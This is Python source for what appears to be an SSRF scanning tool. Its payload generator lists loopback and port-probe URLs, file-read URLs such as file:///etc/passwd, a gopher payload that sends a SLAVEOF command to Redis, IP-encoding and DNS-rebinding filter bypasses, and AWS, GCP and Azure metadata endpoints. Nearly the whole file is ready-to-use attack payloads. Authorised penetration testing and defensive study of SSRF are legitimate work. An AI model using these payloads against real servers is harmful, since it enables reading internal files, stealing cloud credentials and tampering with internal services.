from typing import List, Dict
from dataclasses import dataclass
import time

@dataclass
class Payload:
    value: str
    category: str  # SAFE, INTERNAL, METADATA
    description: str

class PayloadMutator:
    def __init__(self):
        self.payloads = []

    def get_payloads(self, use_internal: bool = False, use_metadata: bool = False, 
                     use_schemes: bool = False, use_bypass: bool = False) -> List[Payload]:
        payloads = []

        # 1. SAFE Payloads (For Differential Analysis)
        # These help establish if the server is fetching external URLs at all
        payloads.append(Payload("http://example.com", "SAFE", "External Baseline (RFC 2606)"))
        payloads.append(Payload("http://non-existent-domain.test", "SAFE", "NXDOMAIN Baseline"))
        payloads.append(Payload("https://www.google.com", "SAFE", "High-Availability External"))

        # 2. INTERNAL Payloads (Tier 2 - PT)
        if use_internal:
            payloads.append(Payload("http://127.0.0.1", "INTERNAL", "Loopback IPv4"))
            payloads.append(Payload("http://localhost", "INTERNAL", "Loopback Hostname"))
            payloads.append(Payload("http://[::1]", "INTERNAL", "Loopback IPv6"))
            payloads.append(Payload("http://0.0.0.0", "INTERNAL", "Any Address"))
            payloads.append(Payload("http://2130706433", "INTERNAL", "Decimal IP (127.0.0.1)"))
            # Common ports
            ports = [22, 80, 443, 8080, 6379] # SSH, HTTP, HTTPS, Web, Redis
            for port in ports:
                 payloads.append(Payload(f"http://127.0.0.1:{port}", "INTERNAL", f"Loopback Port {port}"))

        # 3. SCHEMES Payloads (Tier 3 - Advanced)
        if use_schemes:
            # File Access
            payloads.append(Payload("file:///etc/passwd", "SCHEME", "File Read (Linux)"))
            payloads.append(Payload("file:///c:/windows/win.ini", "SCHEME", "File Read (Windows)"))
            
            # Legacy/Alternative Protocols
            payloads.append(Payload("dict://127.0.0.1:11211/", "SCHEME", "DICT Protocol"))
            payloads.append(Payload("sftp://127.0.0.1:11111/", "SCHEME", "SFTP Protocol"))
            payloads.append(Payload("tftp://127.0.0.1:12346/TEST", "SCHEME", "TFTP Protocol"))
            payloads.append(Payload("ldap://127.0.0.1:389/%0astats%0aquit", "SCHEME", "LDAP Protocol"))
            payloads.append(Payload("gopher://127.0.0.1:6379/_SLAVEOF%20NO%20ONE%0d%0a", "SCHEME", "Gopher Protocol"))
            payloads.append(Payload("netdoc:///etc/passwd", "SCHEME", "Netdoc (Java)"))
            payloads.append(Payload("jar:http://127.0.0.1!/", "SCHEME", "JAR Scheme"))

        # 4. BYPASS Payloads (Tier 3 - Evasion)
        if use_bypass:
            # IPv6
            payloads.append(Payload("http://[0000::1]:80/", "BYPASS", "IPv6 Loopback Long"))
            payloads.append(Payload("http://[::ffff:127.0.0.1]", "BYPASS", "IPv6/IPv4 Embedding"))
            
            # Encodings (Octal, Hex, Dword)
            payloads.append(Payload("http://2130706433/", "BYPASS", "Decimal IP"))
            payloads.append(Payload("http://0177.0.0.1/", "BYPASS", "Octal IP"))
            payloads.append(Payload("http://0x7f000001", "BYPASS", "Hex IP"))
            payloads.append(Payload("http://0/","BYPASS", "0.0.0.0 Short"))
            
            # DNS Rebinding & Redirects (Public Services)
            payloads.append(Payload("http://127.0.0.1.nip.io", "BYPASS", "NIP.IO DNS"))
            payloads.append(Payload("http://localtest.me", "BYPASS", "Localtest.me DNS"))
            payloads.append(Payload("http://localhost.sec-1.si", "BYPASS", "Sec-1 DNS"))
            
            # URL Encoding / Obfuscation
            payloads.append(Payload("http://127.0.0.1/%61dmin", "BYPASS", "URL Encoded Path"))
            payloads.append(Payload("http://127.1", "BYPASS", "Short IP"))

        # 3. METADATA Payloads (Tier 3 - PT Verified)
        if use_metadata:
             payloads.append(Payload("http://169.254.169.254/latest/meta-data/", "METADATA", "AWS Metadata"))
             payloads.append(Payload("http://metadata.google.internal/", "METADATA", "GCP Metadata"))
             payloads.append(Payload("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "METADATA", "Azure Metadata"))

        return payloads

    def load_custom_list(self, filepath: str) -> List[Payload]:
        """Loads payloads from a user-provided file"""
        custom_payloads = []
        try:
            with open(filepath, 'r') as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        custom_payloads.append(Payload(line, "CUSTOM", "User Loaded Payload"))
            return custom_payloads
        except Exception as e:
            print(f"[!] Error loading custom payloads: {e}")
            return []

    def generate_oob_payload(self, domain: str) -> Payload:
        """Generates a unique OOB payload if domain is provided"""
        # In a real implementation, this would generate a unique ID and register it
        # For now, we simulate the structure
        unique_id = int(time.time())
        return Payload(f"http://{unique_id}.{domain}", "SAFE", "OOB DNS Verification")
